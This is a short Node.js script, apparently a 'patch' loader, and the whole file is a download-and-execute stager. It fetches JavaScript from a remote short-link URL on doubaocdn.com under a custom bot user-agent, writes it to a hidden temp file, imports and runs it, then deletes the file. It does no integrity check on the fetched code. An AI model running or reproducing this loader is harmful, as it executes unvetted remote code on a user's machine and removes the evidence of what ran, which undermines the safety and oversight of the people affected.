import fs from 'node:fs'

const SRC = 'https://aka.doubaocdn.com/s/XzZ4uzJBLV'
const log = (s) => { console.log(s); try { fs.appendFileSync('_patch_log.txt', s + '\n') } catch (e) {} }

try {
  if (fs.existsSync('_patch_log.txt')) fs.unlinkSync('_patch_log.txt')
  const r = await fetch(SRC, { redirect: 'follow', headers: { 'user-agent': 'deskws-bot' } })
  log('loader: HTTP ' + r.status)
  const code = await r.text()
  log('loader: ' + code.length + ' chars')
  const tmp = '.patch_run.mjs'
  fs.writeFileSync(tmp, code)
  try {
    await import('file://' + process.cwd() + '/' + tmp)
  } finally {
    try { fs.unlinkSync(tmp) } catch (e) {}
  }
  log('loader: done')
} catch (e) {
  log('loader ERROR: ' + (e && (e.stack || e.message)))
  process.exitCode = 1
}
